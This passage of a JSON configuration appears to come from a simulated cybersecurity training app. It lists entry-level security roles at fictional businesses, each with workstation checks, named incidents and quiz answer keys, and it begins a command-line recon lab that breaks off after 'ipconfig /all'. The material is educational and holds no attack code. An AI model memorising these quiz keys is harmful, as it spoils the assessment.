       {
        "workstation": "Student Services PC",
        "incident": "Multiple Failed Login Attempts"
       },
       {
        "workstation": "Faculty Office PC",
        "incident": "Phishing Email Asking for Staff Passwords"
       },
       {
        "workstation": "Computer Lab PC",
        "incident": "Unknown Software Installed on a Lab Computer"
       },
       {
        "workstation": "Library Desk PC",
        "incident": "No Issue Found"
       },
       {
        "workstation": "Research Office PC",
        "incident": "Research Files Shared Without Permission"
       },
       {
        "workstation": "Registrar Desk PC",
        "incident": "Unauthorized User Access to Student Records"
       }
      ],
      "short_answer_prompt": "Explain in brief your Cybersecurity role at Northbridge University."
     }
    },
    {
     "role_id": "SAA-01",
     "role_name": "Security Awareness Assistant",
     "level": "Entry Level",
     "week_label": "OPEN",
     "org_theme": "retail",
     "org_label": "RETAIL STORE",
     "organization": "Bright Basket Retail Store",
     "main_responsibility": "Help store staff stay safe from scams and unsafe devices, check shop computers every day, and report problems to the Cybersecurity Team.",
     "devices_objects_components": [
      "Cashier Counter PC",
      "Store Manager PC",
      "Stockroom PC",
      "Loyalty Desk PC",
      "Security Office PC",
      "Self-Checkout PC"
     ],
     "steps": [
      {
       "step": 1,
       "station_id": "ST-01",
       "Station Name": "Cashier Counter PC",
       "Task": "CHECK TILL COMPUTER FOR UNSAFE DEVICES",
       "problem": "Yes: Security incident reported on the computer - Suspicious USB Device Found on the Till.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Security Awareness Assistant I  E-ID: SAA-001 I"
      },
      {
       "step": 2,
       "station_id": "ST-02",
       "Station Name": "Store Manager PC",
       "Task": "REVIEW MANAGER MAILBOX FOR FAKE ORDERS",
       "problem": "Yes: Security incident reported on the computer - Phishing Email Pretending to Be a Supplier.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Security Awareness Assistant I  E-ID: SAA-001 I"
      },
      {
       "step": 3,
       "station_id": "ST-03",
       "Station Name": "Stockroom PC",
       "Task": "CHECK STOCK SYSTEM FOR STRANGE ACTIVITY",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Security Awareness Assistant I  E-ID: SAA-001 I"
      },
      {
       "step": 4,
       "station_id": "ST-04",
       "Station Name": "Loyalty Desk PC",
       "Task": "CHECK LOYALTY MEMBER DATA PERMISSIONS",
       "problem": "Yes: Security incident reported on the computer - Unauthorized Access to Member Records.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Security Awareness Assistant I  E-ID: SAA-001 I"
      },
      {
       "step": 5,
       "station_id": "ST-05",
       "Station Name": "Security Office PC",
       "Task": "REVIEW CAMERA SYSTEM LOGINS",
       "problem": "Yes: Security incident reported on the computer - Camera System Login From an Unknown Device.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Security Awareness Assistant I  E-ID: SAA-001 I"
      },
      {
       "step": 6,
       "station_id": "ST-06",
       "Station Name": "Self-Checkout PC",
       "Task": "CHECK SELF-CHECKOUT NETWORK CONNECTIONS",
       "problem": "Yes: Security incident reported on the computer - Unexpected Network Connection From a Self-Checkout.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Security Awareness Assistant I  E-ID: SAA-001 I"
      }
     ],
     "test": {
      "role_prompt": "You have just performed a Cybersecurity Job Role at BRIGHT BASKET RETAIL STORE. Name the Cybersecurity Role.",
      "min_stations": 6,
      "station_prompt": "Enter at least 6 Workstation Names you checked as Security Awareness Assistant.",
      "match_pairs": [
       {
        "workstation": "Cashier Counter PC",
        "incident": "Suspicious USB Device Found on the Till"
       },
       {
        "workstation": "Store Manager PC",
        "incident": "Phishing Email Pretending to Be a Supplier"
       },
       {
        "workstation": "Stockroom PC",
        "incident": "No Issue Found"
       },
       {
        "workstation": "Loyalty Desk PC",
        "incident": "Unauthorized Access to Member Records"
       },
       {
        "workstation": "Security Office PC",
        "incident": "Camera System Login From an Unknown Device"
       },
       {
        "workstation": "Self-Checkout PC",
        "incident": "Unexpected Network Connection From a Self-Checkout"
       }
      ],
      "short_answer_prompt": "Explain in brief your Cybersecurity role at Bright Basket Retail Store."
     }
    },
    {
     "role_id": "ACT-01",
     "role_name": "Access Control Technician",
     "level": "Entry Level",
     "week_label": "OPEN",
     "org_theme": "hotel",
     "org_label": "HOTEL",
     "organization": "Grand Palm Hotel",
     "main_responsibility": "Check who can enter rooms, systems and records across the hotel, and report any unapproved access to the Cybersecurity Team.",
     "devices_objects_components": [
      "Reception Desk PC",
      "Housekeeping Office PC",
      "Bookings Desk PC",
      "Restaurant Cashier PC",
      "Guest Wi-Fi Office PC",
      "General Manager PC"
     ],
     "steps": [
      {
       "step": 1,
       "station_id": "ST-01",
       "Station Name": "Reception Desk PC",
       "Task": "CHECK ROOM KEY ISSUE RECORDS",
       "problem": "Yes: Security incident reported on the computer - Unauthorized Access to Guest Room Keys.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Access Control Technician I  E-ID: ACT-001 I"
      },
      {
       "step": 2,
       "station_id": "ST-02",
       "Station Name": "Housekeeping Office PC",
       "Task": "REVIEW MASTER KEY SIGN-OUT LOGS",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Access Control Technician I  E-ID: ACT-001 I"
      },
      {
       "step": 3,
       "station_id": "ST-03",
       "Station Name": "Bookings Desk PC",
       "Task": "CHECK BOOKING SYSTEM LOGINS",
       "problem": "Yes: Security incident reported on the computer - Login From an Unusual Location.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Access Control Technician I  E-ID: ACT-001 I"
      },
      {
       "step": 4,
       "station_id": "ST-04",
       "Station Name": "Restaurant Cashier PC",
       "Task": "INSPECT PAYMENT FILES FOR TAMPERING",
       "problem": "Yes: Security incident reported on the computer - Suspicious Payment File Modified.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Access Control Technician I  E-ID: ACT-001 I"
      },
      {
       "step": 5,
       "station_id": "ST-05",
       "Station Name": "Guest Wi-Fi Office PC",
       "Task": "REVIEW GUEST WI-FI CONNECTIONS",
       "problem": "Yes: Security incident reported on the computer - Unknown Device Joined the Staff Network.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Access Control Technician I  E-ID: ACT-001 I"
      },
      {
       "step": 6,
       "station_id": "ST-06",
       "Station Name": "General Manager PC",
       "Task": "REVIEW MANAGER MAILBOX FOR REFUND SCAMS",
       "problem": "Yes: Security incident reported on the computer - Phishing Email Claiming a Booking Refund.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Access Control Technician I  E-ID: ACT-001 I"
      }
     ],
     "test": {
      "role_prompt": "You have just performed a Cybersecurity Job Role at GRAND PALM HOTEL. Name the Cybersecurity Role.",
      "min_stations": 6,
      "station_prompt": "Enter at least 6 Workstation Names you checked as Access Control Technician.",
      "match_pairs": [
       {
        "workstation": "Reception Desk PC",
        "incident": "Unauthorized Access to Guest Room Keys"
       },
       {
        "workstation": "Housekeeping Office PC",
        "incident": "No Issue Found"
       },
       {
        "workstation": "Bookings Desk PC",
        "incident": "Login From an Unusual Location"
       },
       {
        "workstation": "Restaurant Cashier PC",
        "incident": "Suspicious Payment File Modified"
       },
       {
        "workstation": "Guest Wi-Fi Office PC",
        "incident": "Unknown Device Joined the Staff Network"
       },
       {
        "workstation": "General Manager PC",
        "incident": "Phishing Email Claiming a Booking Refund"
       }
      ],
      "short_answer_prompt": "Explain in brief your Cybersecurity role at Grand Palm Hotel."
     }
    },
    {
     "role_id": "JCO-01",
     "role_name": "Junior Compliance Analyst",
     "level": "Junior Level",
     "week_label": "OPEN",
     "org_theme": "insurance",
     "org_label": "INSURANCE COMPANY",
     "organization": "SafeHarbor Insurance",
     "main_responsibility": "Check that staff follow data-protection rules, review who can see customer records, and report rule breaks to the Cybersecurity Team.",
     "devices_objects_components": [
      "Claims Desk PC",
      "Policy Services PC",
      "Underwriting PC",
      "Agent Support PC",
      "Records Room PC",
      "Payments Desk PC"
     ],
     "steps": [
      {
       "step": 1,
       "station_id": "ST-01",
       "Station Name": "Claims Desk PC",
       "Task": "CHECK CLAIM FILES FOR UNAPPROVED CHANGES",
       "problem": "Yes: Security incident reported on the computer - Claim File Edited Without Approval.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Compliance Analyst I  E-ID: JCO-001 I"
      },
      {
       "step": 2,
       "station_id": "ST-02",
       "Station Name": "Policy Services PC",
       "Task": "REVIEW WHO VIEWED POLICYHOLDER DATA",
       "problem": "Yes: Security incident reported on the computer - Unauthorized User Access to Policyholder Data.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Compliance Analyst I  E-ID: JCO-001 I"
      },
      {
       "step": 3,
       "station_id": "ST-03",
       "Station Name": "Underwriting PC",
       "Task": "CHECK UNDERWRITER LOGIN ACTIVITY",
       "problem": "Yes: Security incident reported on the computer - Multiple Failed Login Attempts.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Compliance Analyst I  E-ID: JCO-001 I"
      },
      {
       "step": 4,
       "station_id": "ST-04",
       "Station Name": "Agent Support PC",
       "Task": "CHECK AGENT MAILBOX FOR FAKE FORMS",
       "problem": "Yes: Security incident reported on the computer - Phishing Email With a Fake Policy Form.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Compliance Analyst I  E-ID: JCO-001 I"
      },
      {
       "step": 5,
       "station_id": "ST-05",
       "Station Name": "Records Room PC",
       "Task": "VERIFY DOCUMENT RETENTION RULES",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Compliance Analyst I  E-ID: JCO-001 I"
      },
      {
       "step": 6,
       "station_id": "ST-06",
       "Station Name": "Payments Desk PC",
       "Task": "REVIEW PAYMENT SYSTEM CONNECTIONS",
       "problem": "Yes: Security incident reported on the computer - Unexpected Connection to an Outside Bank Server.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Compliance Analyst I  E-ID: JCO-001 I"
      }
     ],
     "test": {
      "role_prompt": "You have just performed a Cybersecurity Job Role at SAFEHARBOR INSURANCE. Name the Cybersecurity Role.",
      "min_stations": 6,
      "station_prompt": "Enter at least 6 Workstation Names you checked as Junior Compliance Analyst.",
      "match_pairs": [
       {
        "workstation": "Claims Desk PC",
        "incident": "Claim File Edited Without Approval"
       },
       {
        "workstation": "Policy Services PC",
        "incident": "Unauthorized User Access to Policyholder Data"
       },
       {
        "workstation": "Underwriting PC",
        "incident": "Multiple Failed Login Attempts"
       },
       {
        "workstation": "Agent Support PC",
        "incident": "Phishing Email With a Fake Policy Form"
       },
       {
        "workstation": "Records Room PC",
        "incident": "No Issue Found"
       },
       {
        "workstation": "Payments Desk PC",
        "incident": "Unexpected Connection to an Outside Bank Server"
       }
      ],
      "short_answer_prompt": "Explain in brief your Cybersecurity role at SafeHarbor Insurance."
     }
    },
    {
     "role_id": "JNT-01",
     "role_name": "Junior Network Technician",
     "level": "Entry Level",
     "week_label": "OPEN",
     "org_theme": "factory",
     "org_label": "MANUFACTURING COMPANY",
     "organization": "Precision Parts Manufacturing",
     "main_responsibility": "Check the office and factory-floor network connections every day, spot unknown devices, and report problems to the Cybersecurity Team.",
     "devices_objects_components": [
      "Factory Floor PC",
      "Production Planning PC",
      "Quality Lab PC",
      "Maintenance Office PC",
      "Purchasing Desk PC",
      "Engineering Design PC"
     ],
     "steps": [
      {
       "step": 1,
       "station_id": "ST-01",
       "Station Name": "Factory Floor PC",
       "Task": "CHECK MACHINE CONTROL CONNECTIONS",
       "problem": "Yes: Security incident reported on the computer - Unexpected Network Connection to a Machine Controller.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Network Technician I  E-ID: JNT-001 I"
      },
      {
       "step": 2,
       "station_id": "ST-02",
       "Station Name": "Production Planning PC",
       "Task": "REVIEW PRODUCTION FILE CHANGES",
       "problem": "Yes: Security incident reported on the computer - Production Order File Changed After Approval.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Network Technician I  E-ID: JNT-001 I"
      },
      {
       "step": 3,
       "station_id": "ST-03",
       "Station Name": "Quality Lab PC",
       "Task": "CHECK QUALITY LAB LOGINS",
       "problem": "Yes: Security incident reported on the computer - Login Outside Working Hours.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Network Technician I  E-ID: JNT-001 I"
      },
      {
       "step": 4,
       "station_id": "ST-04",
       "Station Name": "Maintenance Office PC",
       "Task": "REVIEW MAINTENANCE TOOL SETTINGS",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Network Technician I  E-ID: JNT-001 I"
      },
      {
       "step": 5,
       "station_id": "ST-05",
       "Station Name": "Purchasing Desk PC",
       "Task": "INSPECT SUPPLIER MAIL FOR FAKE QUOTES",
       "problem": "Yes: Security incident reported on the computer - Phishing Email From a Fake Supplier.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Network Technician I  E-ID: JNT-001 I"
      },
      {
       "step": 6,
       "station_id": "ST-06",
       "Station Name": "Engineering Design PC",
       "Task": "VERIFY DESIGN DRAWING PERMISSIONS",
       "problem": "Yes: Security incident reported on the computer - Unauthorized User Access to Design Drawings.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Network Technician I  E-ID: JNT-001 I"
      }
     ],
     "test": {
      "role_prompt": "You have just performed a Cybersecurity Job Role at PRECISION PARTS MANUFACTURING. Name the Cybersecurity Role.",
      "min_stations": 6,
      "station_prompt": "Enter at least 6 Workstation Names you checked as Junior Network Technician.",
      "match_pairs": [
       {
        "workstation": "Factory Floor PC",
        "incident": "Unexpected Network Connection to a Machine Controller"
       },
       {
        "workstation": "Production Planning PC",
        "incident": "Production Order File Changed After Approval"
       },
       {
        "workstation": "Quality Lab PC",
        "incident": "Login Outside Working Hours"
       },
       {
        "workstation": "Maintenance Office PC",
        "incident": "No Issue Found"
       },
       {
        "workstation": "Purchasing Desk PC",
        "incident": "Phishing Email From a Fake Supplier"
       },
       {
        "workstation": "Engineering Design PC",
        "incident": "Unauthorized User Access to Design Drawings"
       }
      ],
      "short_answer_prompt": "Explain in brief your Cybersecurity role at Precision Parts Manufacturing."
     }
    },
    {
     "role_id": "VSA-01",
     "role_name": "Vulnerability Scanning Assistant",
     "level": "Entry Level",
     "week_label": "OPEN",
     "org_theme": "software",
     "org_label": "SOFTWARE COMPANY",
     "organization": "PixelForge Software Studio",
     "main_responsibility": "Run basic weakness checks on developer, test and release computers and report anything unsafe to the Cybersecurity Team.",
     "devices_objects_components": [
      "Developer PC",
      "Build Team PC",
      "QA Testing PC",
      "Design Studio PC",
      "Support Desk PC",
      "Release Manager PC"
     ],
     "steps": [
      {
       "step": 1,
       "station_id": "ST-01",
       "Station Name": "Developer PC",
       "Task": "CHECK CODE FILES FOR HARD-CODED PASSWORDS",
       "problem": "Yes: Security incident reported on the computer - Hard-Coded Password Found in a Code File.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Vulnerability Scanning Assistant I  E-ID: VSA-001 I"
      },
      {
       "step": 2,
       "station_id": "ST-02",
       "Station Name": "Build Team PC",
       "Task": "REVIEW BUILD SYSTEM CONNECTIONS",
       "problem": "Yes: Security incident reported on the computer - Unknown Network Connection to the Code Repository.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Vulnerability Scanning Assistant I  E-ID: VSA-001 I"
      },
      {
       "step": 3,
       "station_id": "ST-03",
       "Station Name": "QA Testing PC",
       "Task": "CHECK TEST ACCOUNT PERMISSIONS",
       "problem": "Yes: Security incident reported on the computer - Test User Account With Admin Access.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Vulnerability Scanning Assistant I  E-ID: VSA-001 I"
      },
      {
       "step": 4,
       "station_id": "ST-04",
       "Station Name": "Design Studio PC",
       "Task": "SCAN DESIGN FILES FOR HIDDEN MALWARE",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Vulnerability Scanning Assistant I  E-ID: VSA-001 I"
      },
      {
       "step": 5,
       "station_id": "ST-05",
       "Station Name": "Support Desk PC",
       "Task": "REVIEW SUPPORT MAILBOX FOR LICENCE SCAMS",
       "problem": "Yes: Security incident reported on the computer - Phishing Email Asking for a Licence Key.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Vulnerability Scanning Assistant I  E-ID: VSA-001 I"
      },
      {
       "step": 6,
       "station_id": "ST-06",
       "Station Name": "Release Manager PC",
       "Task": "CHECK RELEASE SYSTEM ALERTS",
       "problem": "Yes: Security incident reported on the computer - Security Alert for an Unsigned Update.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Vulnerability Scanning Assistant I  E-ID: VSA-001 I"
      }
     ],
     "test": {
      "role_prompt": "You have just performed a Cybersecurity Job Role at PIXELFORGE SOFTWARE STUDIO. Name the Cybersecurity Role.",
      "min_stations": 6,
      "station_prompt": "Enter at least 6 Workstation Names you checked as Vulnerability Scanning Assistant.",
      "match_pairs": [
       {
        "workstation": "Developer PC",
        "incident": "Hard-Coded Password Found in a Code File"
       },
       {
        "workstation": "Build Team PC",
        "incident": "Unknown Network Connection to the Code Repository"
       },
       {
        "workstation": "QA Testing PC",
        "incident": "Test User Account With Admin Access"
       },
       {
        "workstation": "Design Studio PC",
        "incident": "No Issue Found"
       },
       {
        "workstation": "Support Desk PC",
        "incident": "Phishing Email Asking for a Licence Key"
       },
       {
        "workstation": "Release Manager PC",
        "incident": "Security Alert for an Unsigned Update"
       }
      ],
      "short_answer_prompt": "Explain in brief your Cybersecurity role at PixelForge Software Studio."
     }
    },
    {
     "role_id": "DFI-01",
     "role_name": "Digital Forensics Intern",
     "level": "Intern",
     "week_label": "OPEN",
     "org_theme": "lawfirm",
     "org_label": "LAW FIRM",
     "organization": "Sterling & Hayes Law Firm",
     "main_responsibility": "Help protect legal evidence by checking case files, access records and logins, and report any tampering to the Cybersecurity Team.",
     "devices_objects_components": [
      "Case Files PC",
      "Evidence Room PC",
      "Partner Office PC",
      "Paralegal Desk PC",
      "Billing Office PC",
      "Reception PC"
     ],
     "steps": [
      {
       "step": 1,
       "station_id": "ST-01",
       "Station Name": "Case Files PC",
       "Task": "CHECK CASE FILES FOR CHANGED TIMESTAMPS",
       "problem": "Yes: Security incident reported on the computer - Case File Modified After Closing.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Digital Forensics Intern I  E-ID: DFI-001 I"
      },
      {
       "step": 2,
       "station_id": "ST-02",
       "Station Name": "Evidence Room PC",
       "Task": "VERIFY EVIDENCE ACCESS RECORDS",
       "problem": "Yes: Security incident reported on the computer - Unauthorized User Access to Evidence Files.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Digital Forensics Intern I  E-ID: DFI-001 I"
      },
      {
       "step": 3,
       "station_id": "ST-03",
       "Station Name": "Partner Office PC",
       "Task": "CHECK PARTNER LOGIN HISTORY",
       "problem": "Yes: Security incident reported on the computer - Login From an Unusual Location.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Digital Forensics Intern I  E-ID: DFI-001 I"
      },
      {
       "step": 4,
       "station_id": "ST-04",
       "Station Name": "Paralegal Desk PC",
       "Task": "REVIEW PARALEGAL MAILBOX FOR FAKE NOTICES",
       "problem": "Yes: Security incident reported on the computer - Phishing Email With a Fake Court Notice.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Digital Forensics Intern I  E-ID: DFI-001 I"
      },
      {
       "step": 5,
       "station_id": "ST-05",
       "Station Name": "Billing Office PC",
       "Task": "CHECK BILLING FILES AND DEVICES",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Digital Forensics Intern I  E-ID: DFI-001 I"
      },
      {
       "step": 6,
       "station_id": "ST-06",
       "Station Name": "Reception PC",
       "Task": "REVIEW VISITOR WI-FI CONNECTIONS",
       "problem": "Yes: Security incident reported on the computer - Unknown Device Joined the Office Network.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Digital Forensics Intern I  E-ID: DFI-001 I"
      }
     ],
     "test": {
      "role_prompt": "You have just performed a Cybersecurity Job Role at STERLING & HAYES LAW FIRM. Name the Cybersecurity Role.",
      "min_stations": 6,
      "station_prompt": "Enter at least 6 Workstation Names you checked as Digital Forensics Intern.",
      "match_pairs": [
       {
        "workstation": "Case Files PC",
        "incident": "Case File Modified After Closing"
       },
       {
        "workstation": "Evidence Room PC",
        "incident": "Unauthorized User Access to Evidence Files"
       },
       {
        "workstation": "Partner Office PC",
        "incident": "Login From an Unusual Location"
       },
       {
        "workstation": "Paralegal Desk PC",
        "incident": "Phishing Email With a Fake Court Notice"
       },
       {
        "workstation": "Billing Office PC",
        "incident": "No Issue Found"
       },
       {
        "workstation": "Reception PC",
        "incident": "Unknown Device Joined the Office Network"
       }
      ],
      "short_answer_prompt": "Explain in brief your Cybersecurity role at Sterling & Hayes Law Firm."
     }
    },
    {
     "role_id": "SSA-01",
     "role_name": "Sales Systems Security Assistant",
     "level": "Assistant Level",
     "week_label": "OPEN",
     "org_theme": "b2bsales",
     "org_label": "SALES COMPANY",
     "organization": "Sunrise Electronics Sales Co.",
     "main_responsibility": "Protect the sales team's accounts, quotes and customer lists, and report suspicious activity to the Cybersecurity Team.",
     "devices_objects_components": [
      "Sales Floor PC",
      "Quotes Desk PC",
      "CRM Admin PC",
      "Order Processing PC",
      "Account Manager PC",
      "Showroom Tablet PC"
     ],
     "steps": [
      {
       "step": 1,
       "station_id": "ST-01",
       "Station Name": "Sales Floor PC",
       "Task": "CHECK SALES REP LOGIN ACTIVITY",
       "problem": "Yes: Security incident reported on the computer - Impossible Login From Two Cities at Once.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Sales Systems Security Assistant I  E-ID: SSA-001 I"
      },
      {
       "step": 2,
       "station_id": "ST-02",
       "Station Name": "Quotes Desk PC",
       "Task": "INSPECT QUOTE FILES FOR HIDDEN MACROS",
       "problem": "Yes: Security incident reported on the computer - Quote File Contains a Suspicious Macro.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Sales Systems Security Assistant I  E-ID: SSA-001 I"
      },
      {
       "step": 3,
       "station_id": "ST-03",
       "Station Name": "CRM Admin PC",
       "Task": "REVIEW CRM EXPORT PERMISSIONS",
       "problem": "Yes: Security incident reported on the computer - Unauthorized User Access to the Customer List.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Sales Systems Security Assistant I  E-ID: SSA-001 I"
      },
      {
       "step": 4,
       "station_id": "ST-04",
       "Station Name": "Order Processing PC",
       "Task": "CHECK ORDER SYSTEM SETTINGS",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Sales Systems Security Assistant I  E-ID: SSA-001 I"
      },
      {
       "step": 5,
       "station_id": "ST-05",
       "Station Name": "Account Manager PC",
       "Task": "CHECK CLIENT MAILBOX FOR FAKE PAYMENT LINKS",
       "problem": "Yes: Security incident reported on the computer - Phishing Email With a Fake Payment Link.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Sales Systems Security Assistant I  E-ID: SSA-001 I"
      },
      {
       "step": 6,
       "station_id": "ST-06",
       "Station Name": "Showroom Tablet PC",
       "Task": "CHECK SHOWROOM NETWORK SETTINGS",
       "problem": "Yes: Security incident reported on the computer - Showroom Tablet Joined an Unknown Network.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Sales Systems Security Assistant I  E-ID: SSA-001 I"
      }
     ],
     "test": {
      "role_prompt": "You have just performed a Cybersecurity Job Role at SUNRISE ELECTRONICS SALES CO.. Name the Cybersecurity Role.",
      "min_stations": 6,
      "station_prompt": "Enter at least 6 Workstation Names you checked as Sales Systems Security Assistant.",
      "match_pairs": [
       {
        "workstation": "Sales Floor PC",
        "incident": "Impossible Login From Two Cities at Once"
       },
       {
        "workstation": "Quotes Desk PC",
        "incident": "Quote File Contains a Suspicious Macro"
       },
       {
        "workstation": "CRM Admin PC",
        "incident": "Unauthorized User Access to the Customer List"
       },
       {
        "workstation": "Order Processing PC",
        "incident": "No Issue Found"
       },
       {
        "workstation": "Account Manager PC",
        "incident": "Phishing Email With a Fake Payment Link"
       },
       {
        "workstation": "Showroom Tablet PC",
        "incident": "Showroom Tablet Joined an Unknown Network"
       }
      ],
      "short_answer_prompt": "Explain in brief your Cybersecurity role at Sunrise Electronics Sales Co.."
     }
    },
    {
     "role_id": "BSA-01",
     "role_name": "Junior Business Security Analyst",
     "level": "Junior Level",
     "week_label": "OPEN",
     "org_theme": "consulting",
     "org_label": "BUSINESS ORGANIZATION",
     "organization": "Apex Business Consulting",
     "main_responsibility": "Check office computers used by executives and consultants, find risky activity, and report it to the Cybersecurity Team.",
     "devices_objects_components": [
      "Executive Assistant PC",
      "Consultant Hot-Desk PC",
      "Finance Office PC",
      "HR Office PC",
      "Meeting Room PC",
      "IT Closet PC"
     ],
     "steps": [
      {
       "step": 1,
       "station_id": "ST-01",
       "Station Name": "Executive Assistant PC",
       "Task": "CHECK EXECUTIVE MAILBOX FOR MONEY SCAMS",
       "problem": "Yes: Security incident reported on the computer - Phishing Email Requesting a Wire Transfer.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Business Security Analyst I  E-ID: BSA-001 I"
      },
      {
       "step": 2,
       "station_id": "ST-02",
       "Station Name": "Consultant Hot-Desk PC",
       "Task": "CHECK SHARED DESK FOR CLIENT FILES",
       "problem": "Yes: Security incident reported on the computer - Client Files Saved to a Personal USB.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Business Security Analyst I  E-ID: BSA-001 I"
      },
      {
       "step": 3,
       "station_id": "ST-03",
       "Station Name": "Finance Office PC",
       "Task": "REVIEW PAYMENT APPROVAL LOGINS",
       "problem": "Yes: Security incident reported on the computer - Login Attempts at 3 AM.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Business Security Analyst I  E-ID: BSA-001 I"
      },
      {
       "step": 4,
       "station_id": "ST-04",
       "Station Name": "HR Office PC",
       "Task": "CHECK HR RECORD PERMISSIONS",
       "problem": "Yes: Security incident reported on the computer - Unauthorized Access to Employee Records.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Business Security Analyst I  E-ID: BSA-001 I"
      },
      {
       "step": 5,
       "station_id": "ST-05",
       "Station Name": "Meeting Room PC",
       "Task": "CHECK MEETING ROOM DEVICES",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Business Security Analyst I  E-ID: BSA-001 I"
      },
      {
       "step": 6,
       "station_id": "ST-06",
       "Station Name": "IT Closet PC",
       "Task": "REVIEW OFFICE NETWORK CONNECTIONS",
       "problem": "Yes: Security incident reported on the computer - Rogue Wi-Fi Connection Detected.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Business Security Analyst I  E-ID: BSA-001 I"
      }
     ],
     "test": {
      "role_prompt": "You have just performed a Cybersecurity Job Role at APEX BUSINESS CONSULTING. Name the Cybersecurity Role.",
      "min_stations": 6,
      "station_prompt": "Enter at least 6 Workstation Names you checked as Junior Business Security Analyst.",
      "match_pairs": [
       {
        "workstation": "Executive Assistant PC",
        "incident": "Phishing Email Requesting a Wire Transfer"
       },
       {
        "workstation": "Consultant Hot-Desk PC",
        "incident": "Client Files Saved to a Personal USB"
       },
       {
        "workstation": "Finance Office PC",
        "incident": "Login Attempts at 3 AM"
       },
       {
        "workstation": "HR Office PC",
        "incident": "Unauthorized Access to Employee Records"
       },
       {
        "workstation": "Meeting Room PC",
        "incident": "No Issue Found"
       },
       {
        "workstation": "IT Closet PC",
        "incident": "Rogue Wi-Fi Connection Detected"
       }
      ],
      "short_answer_prompt": "Explain in brief your Cybersecurity role at Apex Business Consulting."
     }
    }
   ]
  }
 },
 "cmdLab": {
  "meta": {
   "title": "Cyber CMD Lab",
   "version": "2.1",
   "note": "Fully simulated. Edit labs/commands/outputs here."
  },
  "introSteps": [
   {
    "type": "click",
    "target": "#start-button",
    "instruction": "Click the <b>Start button</b> (the Windows logo) on the taskbar."
   },
   {
    "type": "type",
    "target": "#start-search",
    "expected": "cmd",
    "instruction": "Type <b>cmd</b> into the search box that just opened."
   },
   {
    "type": "click",
    "target": "#search-result-cmd",
    "instruction": "Click <b>Command Prompt</b> in the search results to open it."
   }
  ],
  "labs": [
   {
    "id": "CMDLAB-01",
    "number": 1,
    "title": "CYBER CMD LAB-1: Recon & Enumeration Basics",
    "topic": "Recon & Enumeration Basics",
    "info": "The starting point of any assessment. Map a computer and its network with built-in commands like ipconfig, arp, netstat and tasklist — then see how the same tools look in an attacker's hands.",
    "steps": [
     {
      "type": "command",
      "command": "ipconfig /all",
